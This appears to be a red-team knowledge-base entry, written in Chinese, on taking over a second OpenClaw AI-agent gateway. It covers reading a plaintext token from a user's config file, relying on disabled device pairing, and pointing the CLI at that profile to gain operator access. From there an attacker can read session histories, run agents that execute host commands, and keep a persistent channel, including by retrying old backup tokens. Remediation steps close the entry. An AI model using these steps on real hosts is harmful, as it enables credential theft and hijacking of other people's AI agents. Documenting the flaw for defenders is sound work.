# OpenClaw 多 profile 第二网关：token 明文 + 设备认证关闭 → 免配对接管

> 适用：已拿到主机任意文件读权限（root / 备份 / 镜像 / 目录遍历），且主机上跑 OpenClaw。
> 与 root profile 单实例打法的差异：**按用户 HOME 枚举多套实例**，并利用
> `security.dangerouslyDisableDeviceAuth=true` 跳过设备配对。
> 同主机 root 网关（18789）的完整说明与 ws 协议见 kb id=559，本条只写差异与复现。
> 凭据一律脱敏为 `<REDACTED>`。

## 1. 前置条件

- 对目标主机有任意文件读权限（root、或被部署账号可读 HOME 目录）。
- 主机上存在 OpenClaw 网关进程；可以是多用户 profile、监听非默认端口。
- 不需要：设备配对、任何账号密码、shell 写权限。

## 2. 判存在：多实例枚举（本条核心差异）

只看默认端口会漏掉第二套实例：

```bash
ss -lntp | grep -i openclaw
# LISTEN ... 127.0.0.1:14258 users:(("openclaw",pid=<pid>))
# LISTEN ... 0.0.0.0:18789   users:(("openclaw",pid=<pid>))

find /home /root -maxdepth 4 -name openclaw.json 2>/dev/null
# /root/.openclaw/openclaw.json
# /home/admin/.openclaw/openclaw.json   ← 第二套

ls -la /home/*/.openclaw/ /root/.openclaw/ 2>/dev/null
```

判读：同一个二进制、不同 HOME → 两套独立网关（独立 token、独立端口、独立 session/agent 数据）。

## 3. 读配置（只读）

```bash
jq '.gateway, .auth, .security' /home/admin/.openclaw/openclaw.json
```

典型内容（脱敏）：

```json
{
  "auth":     { "mode": "token", "token": "<REDACTED_32B_HEX>" },
  "gateway":  { "port": 14258 },
  "security": { "dangerouslyDisableDeviceAuth": true }
}
```

要点：

- token 键位置随版本不同：**可能在 `gateway.auth.token`，也可能在顶层 `auth.token`**，
  两种都读一遍，别因为 `jq '.gateway.auth'` 为 null 就判不存在。
- `security.dangerouslyDisableDeviceAuth=true` 是决定性字段：网关只校验 token，
  **完全不做设备配对/设备白名单校验**，因此不存在"设备未配对"这个拦路点。
- token 为定长 hex 静态凭据，无过期时间；改密码/重启网关不会自动轮换。

## 4. 用环境变量把 CLI 指到目标 profile

OpenClaw CLI 以环境变量定位配置与状态，不是简单看 `$HOME` 的 cwd：

```bash
export HOME=/home/admin
export OPENCLAW_CONFIG_PATH=/home/admin/.openclaw/openclaw.json
export OPENCLAW_STATE_DIR=/home/admin/.openclaw

openclaw status
# Gateway local · ws://127.0.0.1:14258 (local loopback) · reachable <N>ms · auth token
```

`reachable` + `auth token` 即证明落盘 token 是**有效凭据**，且 CLI 已用它完成认证。

## 5. 证明 operator 权限（只读）

```bash
openclaw sessions list --json --limit all
# 期望 RC=0，形如 {"count":3,"sessions":[...]}

openclaw agents list --json
# 期望 [{"id":"main","workspace":"/home/admin/.openclaw/workspace"}]
```

能力面（`openclaw --help` 可枚举）：

- `sessions list / tail / export-trajectory` —— 读历史会话内容（常含业务数据、密钥、指令）
- `agents list`、`agent` —— 以该 profile 的 agent 跑任务；`tools.profile=coding` 时可读写宿主文件、执行命令
- `message send / read` —— 以绑定 bot 身份操作 IM（可横向到 IM 应用背后的云文档/云盘）
- `cron list`、`devices list`、`nodes list / invoke`

## 6. 判据汇总

| 观察 | 结论 |
|---|---|
| `ss` 同机多端口 + 多个 HOME 下都有 openclaw.json | 多 profile 部署，逐套处理 |
| `auth.mode=token` + hex token | 落盘 token 可直接用 |
| `security.dangerouslyDisableDeviceAuth=true` | 无需设备配对，token 即 operator |
| `openclaw status` → reachable + auth token | token 有效、认证已完成 |
| `sessions list` / `agents list` 返回正常 JSON | operator RPC 成立（本条实测到此） |
| RPC 回 `invalid token` | 已 rotate/revoke，取 .bak* 旧值再试一次 |

## 7. 影响

- 拿到的是该用户 profile 的 operator 身份：读全部会话轨迹、列 agent、发消息、跑 agent（coding profile ⇒ 宿主命令执行）。
- 与 webshell 相互独立：token 未轮换则 webshell 被清除后通道仍在，属持久化第二通道。
- 同一份配置里通常还混有模型 provider API key、IM appSecret —— 一并按凭据处理、单独登记。
- 同一主机上 root 网关（如 18789）若也明文落盘，往往同时沦陷（见 kb id=559）。

## 8. 修复要点

1. 轮换 gateway token 与全部设备 token（`openclaw devices revoke/rotate`）。
2. 关闭 `dangerouslyDisableDeviceAuth`，恢复设备配对校验。
3. 配置改用 SecretRef / 密钥管理，清理 `*.bak*` 中的明文，收紧 `~/.openclaw` 目录权限（0700）。
4. `gateway.bind` 改 loopback，端口不出本机；远程访问走 SSH 隧道。
